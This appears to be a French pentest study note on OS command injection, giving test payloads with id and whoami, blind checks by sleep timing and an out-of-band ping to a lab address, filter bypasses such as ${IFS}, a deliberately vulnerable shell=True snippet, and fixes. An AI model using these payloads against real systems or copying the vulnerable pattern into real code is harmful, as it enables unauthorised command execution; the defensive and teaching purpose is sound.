---
lang: fr
title: "Injection de commandes : d'un formulaire au shell du système"
permalink: /posts/command-injection-from-a-form-to-the-shell/
date: 2026-12-27 12:50:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, command-injection]
description: "Repérer les fonctions qui appellent le système, prouver l'injection quand rien ne s'affiche, et la corriger pour de bon."
---

## Quand l'utiliser

Quand une page fait une chose qu'un outil système fait bien : ping, résolution DNS, conversion de fichier, archive, sauvegarde, envoi de courriel. Le développeur a peut-être appelé cet outil, avec votre texte dans la commande.

## Commandes rapides

Essayez un séparateur à la fois dans le champ, après une valeur normale :

```text
127.0.0.1; id
127.0.0.1 | id
127.0.0.1 && id
127.0.0.1 & whoami
$(id)
`id`
```

Si rien ne s'affiche, comparez les durées :

```bash
curl -s -o /dev/null -w '%{time_total}\n' --data-urlencode 'host=127.0.0.1' http://10.10.10.10/ping
curl -s -o /dev/null -w '%{time_total}\n' --data-urlencode 'host=127.0.0.1; sleep 5' http://10.10.10.10/ping
```

Ou faites en sorte que le serveur vous contacte :

```bash
sudo tcpdump -ni tun0 icmp
curl -s --data-urlencode 'host=127.0.0.1; ping -c 3 10.10.14.5' http://10.10.10.10/ping
```

## Comment ça marche

L'application construit une ligne de texte et la donne à un shell. Le shell ne sait pas quelle partie vient de vous :

```python
import subprocess
subprocess.run("ping -c 1 " + host, shell=True)
```

Avec `127.0.0.1; id`, il voit deux commandes.

| Séparateur | Linux | Windows (cmd) | Effet |
|---|---|---|---|
| `;` | oui | non | l'une après l'autre |
| `|` | oui | oui | n'affiche que la sortie de la seconde |
| `&&` | oui | oui | la seconde si la première réussit |
| `||` | oui | oui | la seconde si la première échoue |
| `&` | oui | oui | les deux |
| `$( )` et accents graves | oui | non | dans l'argument, même entre guillemets doubles |
| retour à la ligne (`%0a`) | oui | non | comme `;`, et souvent oublié par les filtres |

### Où arrive mon texte ?

S'il est entre guillemets, fermez-les d'abord : `' ; id ; '`. Entre guillemets doubles, `$(id)` marche sans fermer. Entre guillemets simples, rien ne marche tant que vous ne les avez pas fermés.

### Quand un caractère est filtré

Trouvez **lequel**, en les envoyant un par un avec une valeur inoffensive. Une espace peut être remplacée par `${IFS}` sous Linux, ou par une tabulation (`%09`). Si des lettres ou des mots sont bloqués, le filtre est une liste de mots interdits, et c'est le constat à écrire : une telle liste est toujours incomplète.

### L'injection d'arguments

Parfois il n'y a pas de shell, mais votre texte devient une **option** du programme, par exemple une valeur qui commence par `-`. Lisez le manuel de l'outil appelé : certaines options écrivent des fichiers ou lancent des commandes.

## Erreurs fréquentes

- **Oublier d'encoder `&` dans une requête.** Il sépare les paramètres. Utilisez `--data-urlencode`.
- **Tester `id` sous Windows.** Utilisez `whoami`, qui existe des deux côtés.
- **Se fier à un seul délai.** Répétez avec 0, 5 et 10 secondes : la durée doit suivre.
- **Passer directement au reverse shell.** Prouvez d'abord l'exécution, puis identifiez l'utilisateur, le système et les ports sortants.

## Détection et atténuation

- Ne pas appeler de shell. Utiliser la bibliothèque du langage, ou passer les arguments **sous forme de liste** :

```python
import ipaddress, subprocess
address = ipaddress.ip_address(host)
subprocess.run(["ping", "-c", "1", str(address)], timeout=5)
```

- N'accepter que ce qui est attendu (une adresse, un nombre) plutôt que d'interdire des caractères.
- Placer `--` avant les valeurs de l'utilisateur quand l'outil le permet, pour bloquer l'injection d'arguments.
- Faire tourner l'application avec un compte peu privilégié et filtrer son trafic sortant.
- Alerter quand un processus de serveur web lance `sh`, `bash`, `cmd.exe` ou `powershell.exe`.

## Références

- [OWASP : OS Command Injection Defense](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
- [PortSwigger : OS command injection](https://portswigger.net/web-security/os-command-injection)
- [CWE-78](https://cwe.mitre.org/data/definitions/78.html)
